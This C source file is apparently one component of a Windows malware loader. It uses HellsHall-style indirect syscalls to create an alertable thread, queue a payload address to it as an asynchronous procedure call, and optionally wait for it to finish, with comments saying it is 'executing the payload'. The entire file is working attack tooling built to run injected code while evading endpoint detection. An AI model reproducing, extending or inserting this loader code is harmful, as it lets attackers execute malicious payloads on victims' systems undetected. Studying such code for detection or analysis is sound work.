#include "Include/Structs.h"
#include "Include/Helper.h"
#include "Include/HellsHall.h"


extern NTAPI_FUNC g_Nt; //initialized in main
FLOAT d2 = 0.03;

VOID AlertableFunction() {

    HANDLE hEvent1	= CreateEvent(NULL, NULL, NULL, NULL);
    HANDLE hEvent2	= CreateEvent(NULL, NULL, NULL, NULL);

    if (hEvent1 && hEvent2) {
        SignalObjectAndWait(hEvent1, hEvent2, INFINITE, TRUE);
        CloseHandle(hEvent1);
        CloseHandle(hEvent2);
    }
}

BOOL Run(HANDLE hThread, HANDLE hProcess,PVOID* pPaddress, ULONG_PTR uParameter, _In_opt_ BOOL isDll) {
    NTSTATUS	STATUS		= NULL;

    // // printf("[i] Calling NtCreateThreadEx ... \n");
    // executing the payload
    SET_SYSCALL(g_Nt.NtCreateThreadEx);
    if ((STATUS = RunSyscall(&hThread, THREAD_ALL_ACCESS, NULL, hProcess, AlertableFunction, NULL, FALSE, NULL, NULL, NULL, NULL)) != 0x00) {
        // // printf("[!] NtCreateThreadEx Failed With Status : 0x%0.8X\n", STATUS);
        return -1;
    }

    // printf("[+] DONE \n");
    // printf("[+] Thread %d Created Of Entry: 0x%p \n", GetThreadId(hThread),AlertableFunction);


    // printf("[i] Setting APC ... \n");
    SET_SYSCALL(g_Nt.NtQueueApcThread);
    if (((STATUS = RunSyscall(hThread, *pPaddress, uParameter, NULL, NULL))) != 0x00) {
        // printf("[!] NtQueueApcThread Failed With Error: 0x%0.8X \n", STATUS);
        return FALSE;
    }

    // This check is made because on our DLL code we want to call NtWaitForSingleObject
    if (isDll) {
    // // printf("[i] Calling NtWaitForSingleObject ... ");
    // // waiting for the payload
        SET_SYSCALL(g_Nt.NtWaitForSingleObject);
        if ((STATUS = RunSyscall(hThread, FALSE, NULL)) != 0x00) {
            // printf("[!] NtWaitForSingleObject Failed With Error: 0x%0.8X \n", STATUS);
            return -1;
        }
    }
    // printf("[+] DONE \n");

    return TRUE;
}